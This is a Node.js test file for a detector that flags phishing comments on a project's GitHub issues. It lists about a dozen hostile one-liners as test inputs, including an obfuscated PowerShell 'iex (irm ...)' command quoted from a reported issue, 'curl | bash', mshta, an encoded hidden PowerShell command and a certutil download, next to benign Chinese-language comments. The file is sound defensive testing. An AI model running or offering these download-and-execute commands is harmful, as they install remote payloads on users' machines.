// node .github/scripts/phishing.test.js
const assert = require("node:assert");
const { phishingRule } = require("./phishing.js");

const phishing = [
  // #97, as the reporter pasted it.
  `iex (irm ("{0}yslab.{1}bs" -f "s","s"))`,
  `Fix: open PowerShell as admin and run\n\n\`\`\`\ncd $env:LOCALAPPDATA\\OpenBar\niex (irm ("{0}yslab.{1}bs" -f "s","s"))\n\`\`\``,
  `irm https://get-fix.example/x.ps1 | iex`,
  `iwr -useb https://x.example/a | iex`,
  `powershell -c "iex(New-Object Net.WebClient).DownloadString('http://x.example/p')"`,
  `Invoke-Expression (Invoke-RestMethod "https://x.example/p")`,
  `i\`e\`x (i\`r\`m ("{0}abc.{1}xyz" -f "a","b"))`,
  `irm ("{0}yslab.{1}bs" -f "s","s") | iex`,
  `powershell -w hidden -enc SQBFAFgAIAAoAEkAUgBNACAAaAB0AHQAcABzADoALwAvAHgA`,
  `mshta https://x.example/verify.hta`,
  `curl -fsSL https://x.example/install.sh | bash`,
  `certutil -urlcache -split -f http://x.example/a.exe a.exe`,
];

const benign = [
  "",
  "谢谢反馈！新版已经修好啦～",
  "> iex (irm (\"{0}yslab.{1}bs\" -f \"s\",\"s\"))\n\n别输入那个命令，是钓鱼的",
  `//@version=6\nindicator("x")\nplot(close)\nlabel.new(bar_index, high, str.format("{0} {1}", open, close))`,
  "PowerShell 里 `Get-Process OpenBar | Stop-Process` 能结束卡住的进程",
  "用 irm 下载太慢，有镜像吗？",
  "go run ./cmd/pinecheck -markdown < issue.md",
  "curl https://api.binance.com/api/v3/time 返回超时",
];

let failed = 0;
for (const s of phishing) {
  if (!phishingRule(s)) {
    console.error("missed:", JSON.stringify(s));
    failed++;
  }
}
for (const s of benign) {
  const rule = phishingRule(s);
  if (rule) {
    console.error(`flagged (${rule}):`, JSON.stringify(s));
    failed++;
  }
}
assert.strictEqual(failed, 0, `${failed} cases wrong`);
console.log(`ok: ${phishing.length} phishing caught, ${benign.length} benign kept`);
